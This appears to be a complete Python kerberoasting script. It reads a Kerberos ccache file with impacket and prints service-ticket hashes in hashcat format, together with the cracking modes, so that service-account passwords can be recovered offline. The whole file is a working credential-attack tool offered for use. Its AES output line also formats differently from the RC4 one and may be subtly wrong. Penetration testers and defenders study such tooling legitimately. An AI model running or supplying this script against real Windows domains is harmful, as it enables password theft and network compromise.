#!/usr/bin/env python3
"""Extract crackable Kerberos TGS hashes (hashcat format) from a ccache file.

Usage:
    kerberoast-ccache.py /path/to/krb5cc

Prints one hash per service ticket:
    $krb5tgs$23$*<user>$<REALM>$<spn>*$<checksum>$<edata>   (RC4, hashcat -m 13100)
    $krb5tgs$18$...                                        (AES256, -m 19700)
    $krb5tgs$17$...                                        (AES128, -m 19600)

Requires impacket (python3-impacket on Kali).
"""
import binascii
import sys

from impacket.krb5.asn1 import Ticket
from impacket.krb5.ccache import CCache
from pyasn1.codec.der import decoder


def main(path):
    ccache = CCache.loadFile(path)
    if ccache is None:
        print("[-] could not parse ccache", file=sys.stderr)
        return 1

    found = 0
    for cred in ccache.credentials:
        server = cred["server"].prettyPrint().decode("utf-8", "replace")
        if server.upper().startswith("KRBTGT"):
            continue
        try:
            ticket = decoder.decode(cred.ticket["data"], asn1Spec=Ticket())[0]
            etype = int(ticket["enc-part"]["etype"])
            cipher = ticket["enc-part"]["cipher"].asOctets()
        except Exception as exc:  # noqa: BLE001
            print(f"[-] {server}: failed to parse ticket ({exc})", file=sys.stderr)
            continue

        client = cred["client"].prettyPrint().decode("utf-8", "replace")
        user = client.split("@")[0]
        realm = server.split("@")[1] if "@" in server else ""
        spn = server.split("@")[0]
        hexcipher = binascii.hexlify(cipher).decode()

        if etype == 23:  # RC4-HMAC (leading checksum)
            checksum, edata = hexcipher[:32], hexcipher[32:]
            print(f"$krb5tgs$23$*{user}${realm}${spn}*${checksum}${edata}")
        elif etype in (17, 18):  # AES128 / AES256 (trailing checksum)
            checksum, edata = hexcipher[-32:], hexcipher[:-32]
            print(f"$krb5tgs${etype}${user}${realm}${spn}*${checksum}${edata}")
        else:
            print(f"[-] {server}: unsupported etype {etype}", file=sys.stderr)
            continue
        found += 1

    return 0 if found else 2


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(__doc__)
        sys.exit(1)
    sys.exit(main(sys.argv[1]))
